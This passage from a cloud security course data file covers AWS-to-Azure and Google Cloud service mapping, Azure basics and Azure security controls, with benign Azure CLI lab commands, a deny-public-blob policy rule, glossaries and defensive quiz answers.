      {"q": "GuardDuty reports an EC2 instance mining cryptocurrency. A colleague wants to terminate it now. What do you do instead?", "a": "I would enable termination protection and capture evidence first: instance metadata, memory if possible, and snapshots of every volume. Then I would contain it with a quarantine security group and, if needed, a deny NACL so it stops mining and cannot spread. Only after evidence is safe and the root cause understood would it be terminated."},
      {"q": "Why analyse evidence in a separate forensics account?", "a": "The compromised account may still contain attacker access, so anything analysed there could be tampered with or the attacker could see what we know. A separate account with tight access, its own KMS keys, Object Lock and CloudTrail gives a clean environment and a defensible chain of custody. It also limits the blast radius if the evidence contains malware."},
      {"q": "You need to share an encrypted snapshot with the forensics account but the share fails. Why?", "a": "The volume is probably encrypted with the AWS managed aws/ebs key, which cannot be shared with other accounts. I would copy the snapshot, re-encrypting it with a customer managed KMS key whose key policy grants the forensics account permission, then share the copy. This is a reason to prepare such a key before any incident."},
      {"q": "How do you work out what an attacker did with stolen access keys?", "a": "I search CloudTrail across all regions for the access key ID, starting from the first time it appears, and list every API call in order with source IPs and user agents. I check for persistence such as new users, keys, roles or Lambda functions, and for data access through S3 data events or access logs. VPC Flow Logs and GuardDuty findings add context, and the result is a UTC timeline in the incident report."},
      {"q": "What evidence can you collect from a Lambda function that was abused?", "a": "The function's code and configuration for the exact version that ran, its execution role and policies, CloudTrail events showing who changed or invoked it, and CloudWatch Logs from its invocations. If it reached the network through a VPC, Flow Logs help. There is no persistent disk or memory to capture, so logging must be enabled beforehand."}
    ]
  },
  "m-mapping": {
    "bg": "Most large companies now use more than one cloud provider, through acquisitions, a team's preference, a customer's requirement, or a deliberate choice to use one provider's strength such as Google's BigQuery or Microsoft's tie-in with Office and Entra ID. Each provider names and structures its services differently, and attackers take advantage of the gaps between teams who know only one. Microsoft and Google both publish official comparison pages to help AWS engineers translate. Because you already know AWS well, the fastest way to learn Azure and Google Cloud is to map each idea you know to its equivalent and then study the differences, which is where the security mistakes hide. Interviewers ask questions like 'What is the Azure equivalent of an SCP?' to test exactly this.",
    "explain": [
      "This topic is the bridge for the whole phase. It gives you the vocabulary and the structure of Azure and Google Cloud (GCP) in AWS terms. The next topics go deeper into each provider and its security tools.",
      {"h": "Structure: how resources are organised"},
      "Every cloud has a hierarchy, and security policy usually flows down it. Get this right first.",
      {"ul": [
        "**AWS**: Organization, then organisational units (OUs), then **accounts**, then resources. The account is the main security and billing boundary; IAM lives inside each account; SCPs apply to OUs and accounts.",
        "**Azure**: a Microsoft Entra ID **tenant** (the identity directory) sits at the top, then **management groups**, then **subscriptions** (the billing and main isolation boundary, the closest thing to an AWS account), then **resource groups** (folders for related resources that share a lifecycle), then resources.",
        "**Google Cloud**: an **organization** (linked to a Google Workspace or Cloud Identity domain), then **folders**, then **projects** (the closest thing to an AWS account), then resources. Policies set higher up are inherited by everything below."
      ]},
      "A key difference: in AWS, identities (IAM users and roles) belong to an account. In Azure and GCP, identities belong to the directory or domain at the top, and you grant them access at any level of the hierarchy. A permission granted at an Azure management group or a GCP folder applies to every subscription or project beneath it, so a grant high up has a very large blast radius.",
      {"h": "Identity and access models"},
      {"ul": [
        "**AWS IAM**: JSON policies attached to identities or resources, with explicit deny, SCPs and permission boundaries (topic s-iam).",
        "**Azure RBAC**: you create a **role assignment** that joins three things: a security principal (user, group, service principal or managed identity), a role definition (such as Reader or Contributor) and a scope (management group, subscription, resource group or resource). Microsoft Entra ID has its own separate set of directory roles, such as Global Administrator.",
        "**GCP IAM**: an **allow policy** on a resource lists bindings of principals to roles (basic, predefined or custom). Policies are inherited down the hierarchy and add together. GCP also has deny policies."
      ]},
      "Workload identities map too: an EC2 instance profile role is like an Azure **managed identity** or a GCP **service account** attached to a VM.",
      {"h": "Service mapping list"},
      "Core AWS services and their nearest Azure and Google Cloud equivalents. The match is rarely exact, so check the differences before you assume a control behaves the same way.",
      {"ul": [
        "**Accounts and organisation**: AWS Organizations, OUs, accounts | Azure management groups, subscriptions, resource groups | Google Cloud organization, folders, projects",
        "**Guardrail policies**: SCPs and RCPs | Azure Policy (deny effects) | Organization Policy Service constraints and IAM deny policies",
        "**Workforce identity and SSO**: IAM Identity Center | Microsoft Entra ID | Cloud Identity or Google Workspace, plus Workforce Identity Federation",
        "**Access control**: IAM policies and roles | Azure RBAC role assignments | Cloud IAM allow policies and roles",
        "**Workload identity**: IAM role on EC2, Lambda or ECS | Managed identity | Service account",
        "**Virtual machines**: EC2 | Azure Virtual Machines | Compute Engine",
        "**Auto scaling**: EC2 Auto Scaling groups | Virtual Machine Scale Sets | Managed instance groups",
        "**Load balancing**: Elastic Load Balancing (ALB, NLB) | Azure Load Balancer, Application Gateway, Front Door | Cloud Load Balancing",
        "**Functions**: Lambda | Azure Functions | Cloud Run functions (formerly Cloud Functions)",
        "**Serverless containers**: ECS on Fargate | Azure Container Apps, Azure Container Instances | Cloud Run",
        "**Managed Kubernetes**: EKS | AKS | GKE",
        "**Container registry**: ECR | Azure Container Registry | Artifact Registry",
        "**Object storage**: S3 | Azure Blob Storage (inside a storage account) | Cloud Storage",
        "**Block storage**: EBS | Azure Managed Disks | Persistent Disk and Hyperdisk",
        "**File storage**: EFS | Azure Files | Filestore",
        "**Relational databases**: RDS, Aurora | Azure SQL Database, Azure Database for PostgreSQL and MySQL | Cloud SQL, AlloyDB",
        "**NoSQL**: DynamoDB | Azure Cosmos DB | Firestore, Bigtable",
        "**Private network**: VPC (regional) | Virtual Network, VNet (regional) | VPC (global, with regional subnets)",
        "**Instance firewall**: security groups, NACLs | Network security groups (NSGs), Azure Firewall | VPC firewall rules and Cloud NGFW policies",
        "**WAF and DDoS**: AWS WAF, Shield | Azure Web Application Firewall, Azure DDoS Protection | Google Cloud Armor",
        "**Private service access**: VPC endpoints, PrivateLink | Private Endpoint, Private Link | Private Service Connect",
        "**DNS**: Route 53 | Azure DNS | Cloud DNS",
        "**Key management**: KMS | Azure Key Vault (keys) | Cloud KMS",
        "**Secrets**: Secrets Manager | Azure Key Vault (secrets) | Secret Manager",
        "**API audit log**: CloudTrail | Azure Activity Log and Entra ID audit and sign-in logs | Cloud Audit Logs",
        "**Monitoring and logs**: CloudWatch | Azure Monitor, Log Analytics | Cloud Monitoring, Cloud Logging",
        "**Network flow logs**: VPC Flow Logs | Virtual network flow logs | VPC Flow Logs",
        "**Configuration inventory and rules**: AWS Config | Azure Resource Graph, Azure Policy compliance | Cloud Asset Inventory",
        "**Threat detection**: GuardDuty | Microsoft Defender for Cloud workload protection plans | Security Command Center threat detection services",
        "**Posture dashboard**: Security Hub | Defender for Cloud (secure score, CSPM) | Security Command Center",
        "**SIEM**: (Security Lake plus a partner SIEM) | Microsoft Sentinel | Google Security Operations",
        "**Events**: EventBridge | Event Grid | Eventarc",
        "**Native infrastructure as code**: CloudFormation | ARM templates and Bicep | Infrastructure Manager (runs Terraform)",
        "**Serverless SQL analytics**: Athena | Azure Data Explorer, Synapse serverless SQL | BigQuery"
      ]},
      {"h": "Differences that cause security mistakes"},
      {"ul": [
        "**Inheritance surprises**: an Owner role granted at an Azure subscription, or Editor at a GCP folder, quietly gives access to everything below. Always ask 'at which scope?'",
        "**Default identities**: historically, GCP's default Compute Engine service account received the broad Editor role, and VMs used it automatically. Azure storage accounts have account access keys that grant full data access, bypassing RBAC, unless shared key access is disabled.",
        "**Global versus regional networks**: a GCP VPC spans all regions, so one firewall rule can affect workloads worldwide.",
        "**Logging defaults differ**: GCP Admin Activity audit logs are always on, but Data Access logs are mostly off by default; Azure resource logs need diagnostic settings to be kept or sent to a workspace. Do not assume CloudTrail-like coverage.",
        "**Different words for the same thing**: Azure 'service principal' and GCP 'service account' are both machine identities, but with different credential and federation options."
      ]},
      "Multi-cloud posture tools such as Prowler, Defender for Cloud and Security Command Center (topic m-cspm) help you see all three side by side, and AI assistants can translate a policy from one cloud's syntax to another, but you should understand the mapping yourself so you can spot a wrong translation."
    ],
    "terms": [
      ["Multi-cloud", "Using services from more than one public cloud provider in the same organisation."],
      ["Microsoft Entra ID", "Microsoft's cloud identity directory (formerly Azure Active Directory), holding users, groups and application identities for Azure and Microsoft 365."],
      ["Tenant", "A dedicated instance of Microsoft Entra ID that represents one organisation; all its Azure subscriptions trust it for identity."],
      ["Management group", "An Azure container above subscriptions used to apply policy and access to many subscriptions at once."],
      ["Subscription", "An Azure billing and isolation unit that holds resources, roughly equivalent to an AWS account."],
      ["Resource group", "An Azure container for related resources that share a lifecycle; deleting it deletes everything in it."],
      ["Project", "The Google Cloud container that holds resources, enables APIs and links to billing, roughly equivalent to an AWS account."],
      ["Folder", "A Google Cloud grouping of projects or other folders under the organization, used to apply policy, like an AWS OU."],
      ["Role assignment", "In Azure RBAC, the link of a principal, a role definition and a scope that grants access."],
      ["Allow policy", "In Google Cloud IAM, the set of bindings on a resource that grant roles to principals; inherited by child resources."],
      ["Managed identity", "An Azure identity automatically managed for a resource such as a VM or function, used to call other Azure services without stored secrets."],
      ["Service account", "A Google Cloud identity for workloads rather than people, attached to VMs, Cloud Run services and other resources."],
      ["Scope", "The level of the resource hierarchy where a permission or policy is applied; it covers that level and everything below it."]
    ],
    "lab": {
      "title": "Translate your AWS 3-tier app to Azure and Google Cloud on paper",
      "cost": "Free",
      "steps": [
        "Take the 3-tier VPC app you built in the AWS engineering phase project and list every AWS service and security control it uses (VPC, subnets, security groups, ALB, EC2 Auto Scaling, RDS, S3, KMS, IAM roles, CloudTrail, GitHub OIDC role).",
        "Open Microsoft's 'AWS to Azure services comparison' page and Google's 'Compare AWS and Azure services to Google Cloud' page.",
        "For each item, write the Azure and Google Cloud equivalent in a three-column table in your GitHub repo.",
        "Add a fourth column, 'Difference that matters for security', and fill it for at least eight rows (for example: GCP VPC is global; Azure storage account keys bypass RBAC; GCP Data Access logs are off by default).",
        "Draw the resource hierarchy for each cloud for a company with a production and a development environment: AWS OUs and accounts, Azure management groups and subscriptions, GCP folders and projects.",
        "Mark on each drawing where you would apply the guardrail policies (SCPs, Azure Policy, Organization Policy) and where you would grant a security team read-only access.",
        "Ask an AI assistant to produce the same table, then compare it with yours and the official pages, and note any mistakes it made."
      ],
      "verify": "Your repo contains the mapping table with sources and at least eight security differences, plus three hierarchy diagrams showing where guardrails and access are applied."
    },
    "resources": [
      {"t": "Azure for AWS professionals", "u": "https://learn.microsoft.com/en-us/azure/architecture/aws-professional/", "k": "Docs", "free": true},
      {"t": "AWS to Azure services comparison", "u": "https://learn.microsoft.com/en-us/azure/architecture/aws-professional/services", "k": "Docs", "free": true},
      {"t": "Compare AWS and Azure services to Google Cloud", "u": "https://cloud.google.com/docs/get-started/aws-azure-gcp-service-comparison", "k": "Docs", "free": true},
      {"t": "Google Cloud resource hierarchy", "u": "https://cloud.google.com/resource-manager/docs/cloud-platform-resource-hierarchy", "k": "Docs", "free": true},
      {"t": "Organize your Azure resources with management groups", "u": "https://learn.microsoft.com/en-us/azure/governance/management-groups/overview", "k": "Docs", "free": true},
      {"t": "Google Cloud Well-Architected Framework", "u": "https://cloud.google.com/architecture/framework", "k": "Docs", "free": true}
    ],
    "check": [
      {"q": "What are the Azure and Google Cloud equivalents of an AWS SCP, and how do they differ?", "a": "In Azure it is Azure Policy assigned at a management group or subscription with a Deny effect, which blocks non-compliant resource configurations; RBAC deny assignments exist but are limited. In Google Cloud it is the Organization Policy Service, whose constraints restrict configurations such as external IPs, plus IAM deny policies, which block specific permissions. SCPs limit which API actions principals can perform, while Azure Policy and Org Policy mostly restrict what resource settings are allowed, so the controls overlap but are not identical."},
      {"q": "Where does identity live in each of the three clouds?", "a": "In AWS, IAM users and roles live inside each account, with IAM Identity Center providing central workforce access. In Azure, identities live in the Microsoft Entra ID tenant, above all subscriptions. In Google Cloud, users and groups come from Cloud Identity or Google Workspace at the organization level, while service accounts are created inside projects."},
      {"q": "A developer was given the Owner role on an Azure management group 'for a quick fix'. Why is this dangerous?", "a": "Role assignments are inherited, so Owner at a management group gives full control, including the right to grant access to others, over every subscription and resource beneath it. A compromise of that one developer account becomes a compromise of all those environments. The grant should be removed and replaced with a scoped, time-limited role, ideally through Privileged Identity Management."},
      {"q": "Name two default behaviours in Azure or Google Cloud that surprise AWS engineers.", "a": "In Google Cloud, Data Access audit logs, the rough equivalent of CloudTrail data events, are mostly off by default, and a VPC is global rather than regional. In Azure, storage account access keys give full access to the data and bypass RBAC unless shared key authorisation is disabled, and resource-level logs are not kept unless diagnostic settings send them somewhere."},
      {"q": "Why do companies end up multi-cloud, and what is the main security risk?", "a": "Usually through acquisitions, specific services one provider does best, customer or regulatory demands, or teams choosing different tools. The main risk is uneven coverage: guardrails, logging, identity controls and monitoring are strong in the primary cloud and weak or missing in the others, and few staff know the second cloud well enough to notice. A shared control baseline and a single posture view across all clouds reduce that risk."}
    ]
  },
  "m-azure": {
    "bg": "Microsoft Azure launched publicly in 2010 and is one of the three largest public clouds, especially popular with enterprises that already use Windows Server, Active Directory and Microsoft 365. Many Indian IT services firms and their global clients run major workloads on Azure, so job descriptions often ask for 'AWS or Azure' or both. Azure's design differs from AWS in its resource hierarchy, its identity directory and its networking defaults, so knowing AWS gets you most of the way, but not all of it. Before you can secure Azure (next topic), you need to be able to build and read a basic Azure environment: subscriptions, resource groups, virtual networks, VMs, storage and the tools used to manage them.",
    "explain": [
      "Use the mapping from the previous topic as your guide. This topic walks through the core Azure building blocks in the order you would create them, and points out where Azure behaves differently from AWS.",
      {"h": "Azure Resource Manager and the hierarchy"},
      "Every action in Azure, whether from the portal, the Azure CLI, PowerShell, Terraform or Bicep, goes through **Azure Resource Manager (ARM)**, the single management API. ARM checks your identity with Microsoft Entra ID, checks your Azure RBAC permissions, applies Azure Policy, then performs the request and records it in the **Activity Log** (Azure's control-plane audit log, the closest thing to CloudTrail management events).",
      "Resources live in a **resource group**, inside a **subscription**, under optional **management groups**, all trusting one Entra ID **tenant**. Each resource has an ID that shows this path, for example `/subscriptions/<sub-id>/resourceGroups/rg-web/providers/Microsoft.Compute/virtualMachines/vm-web-01`. Resource providers such as `Microsoft.Compute` and `Microsoft.Storage` are like AWS service namespaces.",
      {"h": "Regions and availability"},
      "Azure has regions (for example Central India in Pune, South India in Chennai and West India in Mumbai) and, in many regions, **availability zones**: separate datacentres with independent power and networking. Many regions are also grouped into region pairs for disaster recovery. Unlike AWS, an Azure subnet is not tied to a zone; you choose the zone per VM or service.",
      {"h": "Networking"},
      {"ul": [
        "**Virtual network (VNet)**: a private network in one region with an address space such as 10.10.0.0/16, divided into subnets.",
        "**Network security group (NSG)**: stateful allow or deny rules with priorities (lower number wins), attached to a subnet or a network interface. It combines ideas from AWS security groups (stateful) and NACLs (ordered rules with explicit deny). Default rules allow traffic within the VNet and outbound to the internet, and deny other inbound traffic.",
        "**VNet peering**, **VPN Gateway** and **ExpressRoute**: like VPC peering, Site-to-Site VPN and Direct Connect.",
        "**Azure Bastion**: a managed service for RDP and SSH through the portal without public IPs on VMs, similar in purpose to Session Manager.",
        "**Private Endpoint**: gives a PaaS service such as a storage account a private IP inside your VNet."
      ]},
      {"h": "Compute, storage and data"},
      {"ul": [
        "**Virtual Machines** and **Virtual Machine Scale Sets**: like EC2 and Auto Scaling groups. VM sizes have names such as Standard_B1s.",
        "**App Service**: a managed platform for web apps; **Azure Functions**: serverless functions; **Azure Container Apps** and **AKS** for containers.",
        "**Storage account**: one resource that holds Blob containers (object storage), Azure Files, Queues and Tables. Its name must be globally unique. Access can use Entra ID with RBAC, **account keys** (two full-access keys per account) or **shared access signatures (SAS)**, signed URLs or tokens that grant limited, time-bound access.",
        "**Azure SQL Database**, **Azure Database for PostgreSQL/MySQL** and **Cosmos DB**: managed databases.",
        "**Key Vault**: keys, secrets and certificates in one service."
      ]},
      {"h": "Example: building a small environment with the Azure CLI"},
      {"code": "az login\naz account set --subscription \"My Sandbox\"\naz group create --name rg-lab --location centralindia\naz network vnet create -g rg-lab -n vnet-lab --address-prefix 10.10.0.0/16 \\\n  --subnet-name snet-app --subnet-prefix 10.10.1.0/24\naz storage account create -n stlab$RANDOM -g rg-lab -l centralindia --sku Standard_LRS \\\n  --allow-blob-public-access false --min-tls-version TLS1_2\naz vm create -g rg-lab -n vm-lab --image Ubuntu2204 --size Standard_B1s \\\n  --vnet-name vnet-lab --subnet snet-app --public-ip-address \"\" \\\n  --admin-username azureuser --generate-ssh-keys --assign-identity\naz resource list -g rg-lab -o table\naz group delete --name rg-lab --yes --no-wait", "lang": "bash"},
      "`--public-ip-address \"\"` creates the VM with no public IP, and `--assign-identity` gives it a system-assigned managed identity so code on it can call Azure without stored secrets. Deleting the resource group removes everything inside it, which makes cleanup easy in labs and dangerous in production (protect production groups with a delete **resource lock**).",
      {"h": "Security angle and common mistakes"},
      {"ul": [
        "**Public IPs and open NSG rules**: RDP (3389) or SSH (22) allowed from Any is one of the most common Azure findings. Use Bastion or just-in-time access instead.",
        "**Storage account keys and long-lived SAS tokens** leaked in code or config give full or broad data access. Prefer Entra ID authentication and disable shared key access where possible.",
        "**Owner or Contributor granted too widely**: Contributor can change almost everything except access; Owner can also grant access.",
        "**Activity Log only kept for a limited time** unless you export it with a diagnostic setting to a Log Analytics workspace or storage account. Resource logs (data plane) need diagnostic settings too.",
        "**Confusing tenants and subscriptions**: a user can see several subscriptions from different tenants; always check `az account show` before running commands."
      ]},
      "AI help: Microsoft Copilot in Azure can answer questions about your resources and draft CLI commands in the portal. Treat its output as a draft and read it before running."
    ],
    "terms": [
      ["Azure Resource Manager", "The single management layer and API for Azure; every create, change and delete request passes through it."],
      ["Activity Log", "Azure's subscription-level log of control-plane operations (who did what to which resource and when)."],
      ["Resource provider", "An Azure service namespace, such as Microsoft.Compute or Microsoft.Storage, that supplies resource types."],
      ["Availability zone", "A physically separate group of datacentres within an Azure region, with independent power, cooling and networking."],
      ["VNet", "Azure Virtual Network: a private, regional network divided into subnets, equivalent to an AWS VPC."],
      ["Network security group", "A set of prioritised, stateful allow and deny rules applied to a subnet or network interface."],
      ["Azure Bastion", "A managed jump service for SSH and RDP into VMs through the Azure portal without exposing public IPs."],
      ["Storage account", "An Azure resource that contains Blob, File, Queue and Table storage, with its own network and access settings."],
      ["Account key", "One of two secret keys that give full access to a storage account's data, bypassing Entra ID permissions."],
      ["Shared access signature", "A signed token or URL granting limited, time-bound access to storage resources; anyone holding it has that access."],
      ["Bicep", "Microsoft's domain-specific language for Azure infrastructure as code, which compiles to ARM JSON templates."],
      ["Resource lock", "A setting (CanNotDelete or ReadOnly) on a subscription, resource group or resource that blocks deletion or changes, even by owners."],
      ["Azure CLI", "The cross-platform `az` command-line tool for managing Azure, also available in the browser through Azure Cloud Shell."]
    ],
    "lab": {
      "title": "Build and tear down a private VM environment in Azure",
      "cost": "Free tier",
      "steps": [
        "Create your own Azure free account (check the current offer on the Azure free services page; it needs a card for identity checks). Never use an employer's subscription. In Cost Management, create a budget with an email alert at a small amount.",
        "Open Azure Cloud Shell (Bash) from the portal top bar, or install the Azure CLI locally, and run `az account show` to confirm the subscription.",
        "Run the commands from this topic to create the resource group, VNet, storage account and VM in Central India (choose another region if Standard_B1s is unavailable).",
        "In the portal, open the VM's Networking page and read the NSG's default rules. Note which are allow and which are deny and their priorities.",
        "Open the storage account's Configuration page and confirm 'Allow Blob anonymous access' is Disabled and minimum TLS is 1.2. Check Access keys and note that the keys exist.",
        "Open the subscription's Activity Log and find the create events for each resource, with your user as the caller.",
        "Run `az vm identity show -g rg-lab -n vm-lab` and note the principal ID of the managed identity.",
        "Delete everything with `az group delete --name rg-lab --yes`, then confirm with `az group list -o table`."
      ],
      "verify": "You can show Activity Log entries for the creation of each resource, the VM had no public IP and had a managed identity, and `az group list` no longer shows rg-lab."
    },
    "resources": [
      {"t": "Microsoft Azure Fundamentals: Describe cloud concepts (AZ-900 learning path)", "u": "https://learn.microsoft.com/en-us/training/paths/az-900-describe-cloud-concepts/", "k": "Course", "free": true},
      {"t": "What is Azure Resource Manager?", "u": "https://learn.microsoft.com/en-us/azure/azure-resource-manager/management/overview", "k": "Docs", "free": true},
      {"t": "What is Azure Virtual Network?", "u": "https://learn.microsoft.com/en-us/azure/virtual-network/virtual-networks-overview", "k": "Docs", "free": true},
      {"t": "Azure CLI documentation", "u": "https://learn.microsoft.com/en-us/cli/azure/", "k": "Docs", "free": true},
      {"t": "Azure free services", "u": "https://azure.microsoft.com/en-us/pricing/free-services", "k": "Docs", "free": true},
      {"t": "Microsoft Certified: Azure Administrator Associate (AZ-104)", "u": "https://learn.microsoft.com/en-us/credentials/certifications/azure-administrator/", "k": "Course", "free": true}
    ],
    "check": [
      {"q": "How does an Azure network security group differ from an AWS security group?", "a": "Both are stateful, but an NSG has prioritised rules that can explicitly allow or deny, evaluated from lowest priority number to highest, while AWS security groups only have allow rules. An NSG can be attached to a subnet, a network interface or both, so traffic may need to pass two NSGs. NSGs also come with default rules allowing traffic within the VNet and outbound internet."},
      {"q": "A developer's code contains a storage account connection string with an account key. What is the risk and the fix?", "a": "The account key gives full read, write and delete access to all data in the storage account and is not limited by RBAC, so anyone who finds the code has that access. I would rotate (regenerate) the key immediately, move the application to a managed identity with a narrow RBAC role such as Storage Blob Data Reader, and disable shared key access on the account if nothing else needs it. Then I would check storage logs for use of the old key."},
      {"q": "What is the AWS equivalent of an Azure resource group, and how do they differ?", "a": "There is no exact equivalent; the closest are tags or a CloudFormation stack grouping related resources. A resource group is a real container: every Azure resource must be in exactly one, RBAC and policy can be applied to it, and deleting it deletes everything in it. That makes it useful for lifecycle management but dangerous without resource locks."},
      {"q": "Where would you look to find out who deleted a VM in Azure yesterday?", "a": "The subscription's Activity Log, filtered by the operation Delete Virtual Machine, which shows the caller, time and status. If the Activity Log is exported to a Log Analytics workspace or Microsoft Sentinel, I would query the AzureActivity table with KQL. Entra ID sign-in logs then show where that caller signed in from."},
      {"q": "Why is `--public-ip-address \"\"` with Azure Bastion better than opening SSH to the internet?", "a": "Without a public IP the VM cannot be reached directly from the internet, which removes it from scanning and brute-force attacks. Bastion lets admins connect through the portal over TLS using their Entra ID identity, so access is logged and can require MFA and Conditional Access. It is the Azure counterpart of using Session Manager instead of open port 22 in AWS."}
    ]
  },
  "m-azuresec": {
    "bg": "In Azure, identity is the security boundary even more than in AWS, because the same Microsoft Entra ID tenant controls access to Azure, Microsoft 365 email and thousands of connected applications. Many large breaches against Microsoft environments, such as password spraying and illicit consent-grant attacks, targeted identity rather than servers. Microsoft renamed Azure Active Directory to Microsoft Entra ID in 2023, and merged its earlier Azure Security Center and Azure Defender products into Microsoft Defender for Cloud. Azure Policy is the main tool for enforcing secure configuration at scale. These three services are the core of the AZ-500 exam and of most Azure security engineer jobs.",
    "explain": [
      "This topic covers the three pillars of Azure security: identity (Microsoft Entra ID), posture and threat protection (Microsoft Defender for Cloud) and guardrails (Azure Policy), plus Key Vault and logging. Keep the AWS equivalents from m-mapping in mind.",
      {"h": "Microsoft Entra ID: the identity plane"},
      {"ul": [
        "**Users and groups**: people, either created in the tenant or invited as guests from other organisations.",
        "**App registrations and service principals**: an app registration defines an application; its service principal is the identity of that application in a tenant, which receives permissions. Service principals can authenticate with client secrets, certificates or federated credentials (topic m-federation). Leaked client secrets are a common Azure equivalent of leaked AWS access keys.",
        "**Managed identities**: service principals managed by Azure for a resource, with no secret for you to handle. Prefer them for workloads running in Azure.",
        "**Conditional Access**: if-then policies evaluated at sign-in, such as 'require MFA for all admins' or 'block sign-ins from outside India for this app'. It needs Entra ID P1 licensing; tenants without it should use **security defaults**, a free baseline that requires MFA registration and blocks legacy authentication.",
        "**Privileged Identity Management (PIM)**: makes admin roles **eligible** rather than permanent, so a user activates a role for a limited time, with MFA, justification and optional approval. This is just-in-time access.",
        "**Entra ID Protection**: risk scoring of users and sign-ins, such as leaked credentials or impossible travel."
      ]},
      "There are two separate role systems. **Entra roles** (Global Administrator, Application Administrator, and so on) control the directory. **Azure RBAC roles** (Owner, Contributor, Reader, and service-specific roles) control Azure resources. A Global Administrator can turn on 'access management for Azure resources' to give themselves User Access Administrator over every subscription, so Entra admin roles must be protected as highly as Azure Owner.",
      {"h": "Microsoft Defender for Cloud"},
      "Defender for Cloud (formerly Azure Security Center and Azure Defender) has two halves:",
      {"ul": [
        "**Cloud security posture management (CSPM)**: continuously checks your resources against the Microsoft cloud security benchmark, gives recommendations and a **secure score**. Foundational CSPM is included at no extra charge; the paid Defender CSPM plan adds attack path analysis, agentless scanning and more (check the current pricing page).",
        "**Cloud workload protection**: paid Defender plans for Servers, Storage, SQL, Containers, Key Vault, Resource Manager and others, which raise security alerts for threats such as malware uploads, suspicious key access or crypto-mining. These alerts feed Microsoft Sentinel or Defender XDR."
      ]},
      "Defender for Cloud can also connect to AWS accounts and Google Cloud projects and assess them, which you will use in m-cspm.",
      {"h": "Azure Policy"},
      "An Azure Policy **definition** is a JSON rule describing a condition on resource properties and an **effect**. Definitions are grouped into **initiatives** (policy sets) and **assigned** to a scope. Effects include `Deny` (block the request), `Audit` (allow but mark non-compliant), `Modify` and `Append` (change the request), `DeployIfNotExists` (deploy a related resource, such as a diagnostic setting) and `Disabled`. Example: block storage accounts that allow anonymous blob access.",
      {"code": "{\n  \"if\": {\n    \"allOf\": [\n      { \"field\": \"type\", \"equals\": \"Microsoft.Storage/storageAccounts\" },\n      { \"field\": \"Microsoft.Storage/storageAccounts/allowBlobPublicAccess\", \"equals\": \"true\" }\n    ]\n  },\n  \"then\": { \"effect\": \"deny\" }\n}", "lang": "json"},
      "Azure Policy is like a mix of AWS Config rules (audit), SCPs (deny) and Config auto-remediation (DeployIfNotExists). Microsoft ships hundreds of built-in definitions and regulatory initiatives, such as CIS and ISO 27001 mappings, so check the built-ins before writing your own.",
      {"h": "Secrets, network and logs"},
      {"ul": [
        "**Key Vault**: use the Azure RBAC permission model rather than legacy access policies, enable soft delete and purge protection, and reach it through a private endpoint.",
        "**Network**: Azure Firewall, Web Application Firewall and DDoS Protection, plus Defender for Servers' just-in-time VM access, which opens management ports only on request.",
        "**Logs**: send Entra sign-in and audit logs, the Activity Log and resource diagnostic logs to a Log Analytics workspace, then to Microsoft Sentinel for detection (topic r-siem). AI help comes through Microsoft Security Copilot, which works across Defender, Entra and Sentinel."
      ]},
      {"h": "Common attacks and mistakes"},
      {"ul": [
        "**Password spraying** against users without MFA; fix with MFA through Conditional Access or security defaults and blocking legacy authentication.",
        "**Illicit consent grants**: a user is tricked into granting a malicious app access to their mail or files. Restrict user consent to verified publishers or low-risk permissions.",
        "**Over-privileged service principals** with long-lived secrets, often with Owner on a subscription.",
        "**Permanent Global Administrators** instead of PIM, and no emergency break-glass accounts excluded from Conditional Access.",
        "**Policies in Audit forever**: audit is a good start, but critical rules should move to Deny once exceptions are handled.",
        "Attack tools you will meet in labs: AzureHound (BloodHound for Entra and Azure) and ROADtools, which map identity attack paths."
      ]}
    ],
    "terms": [
      ["Service principal", "The identity of an application or automation in an Entra ID tenant, which is granted permissions and can sign in with a secret, certificate or federated credential."],
      ["App registration", "The definition of an application in Entra ID, including its credentials and requested permissions; its service principal is the instance in a tenant."],
      ["Conditional Access", "Entra ID policies that decide at sign-in whether to allow, block or require extra steps such as MFA, based on user, app, location, device and risk."],
      ["Security defaults", "A free, preconfigured set of Entra ID protections, including MFA registration and blocking legacy authentication, for tenants without Conditional Access."],
      ["Privileged Identity Management", "An Entra ID feature that makes admin roles time-limited and activated on request, with MFA, approval and auditing."],
      ["Just-in-time access", "Granting privileged access only when needed, for a limited period, instead of permanently."],
      ["Entra roles", "Directory administration roles such as Global Administrator, separate from Azure RBAC roles that govern Azure resources."],
      ["Microsoft Defender for Cloud", "Azure's CSPM and cloud workload protection service, covering Azure, AWS and Google Cloud."],
      ["Secure score", "A Defender for Cloud measurement of how many security recommendations you have implemented, shown as a percentage."],
      ["Azure Policy", "A service that evaluates resources against JSON rules and can audit, deny, modify or deploy resources to enforce standards."],
      ["Policy effect", "What Azure Policy does when a rule matches: for example Deny, Audit, Modify, Append, DeployIfNotExists or Disabled."],
      ["Initiative", "A group of Azure Policy definitions assigned together, often representing a standard such as CIS."],
      ["Illicit consent grant", "An attack where a user is tricked into granting a malicious application permission to access their data."],
      ["Break-glass account", "An emergency admin account excluded from normal controls such as Conditional Access, tightly monitored, used only if normal admin access fails."]
    ],
    "lab": {
      "title": "Enforce a storage guardrail with Azure Policy and read your secure score",
      "cost": "Free tier",
      "steps": [
        "In your own Azure free account (budget alert on), open Microsoft Entra ID, Properties, Manage security defaults, and confirm security defaults are enabled. Register MFA for your account.",
        "In Cloud Shell, create a resource group: `az group create -n rg-policy-lab -l centralindia`.",
        "Save the policy rule from this topic as `rules.json`, then run `az policy definition create --name deny-public-blob --display-name \"Deny public blob access\" --rules rules.json --mode Indexed`.",
        "Assign it to the resource group: `az policy assignment create --name deny-public-blob --policy deny-public-blob --scope $(az group show -n rg-policy-lab --query id -o tsv)`. Wait while the assignment takes effect (it can take up to about 30 minutes).",
        "Try to break the rule: `az storage account create -n stbad$RANDOM -g rg-policy-lab -l centralindia --sku Standard_LRS --allow-blob-public-access true`. It should fail with RequestDisallowedByPolicy. Then create one with `--allow-blob-public-access false`, which should succeed.",
        "Open Defender for Cloud, Recommendations, and note your secure score and the top three recommendations for your subscription. Do not enable paid Defender plans.",
        "Open Policy, Compliance and find your assignment and its compliance state.",
        "Clean up: `az group delete -n rg-policy-lab --yes`, `az policy assignment delete --name deny-public-blob --scope <rg-id>` if still present, and `az policy definition delete --name deny-public-blob`."
      ],
      "verify": "The create command with public access enabled returns a RequestDisallowedByPolicy error naming your policy, and the compliant storage account was created successfully."
    },
    "resources": [
      {"t": "What is Microsoft Entra ID?", "u": "https://learn.microsoft.com/en-us/entra/fundamentals/whatis", "k": "Docs", "free": true},
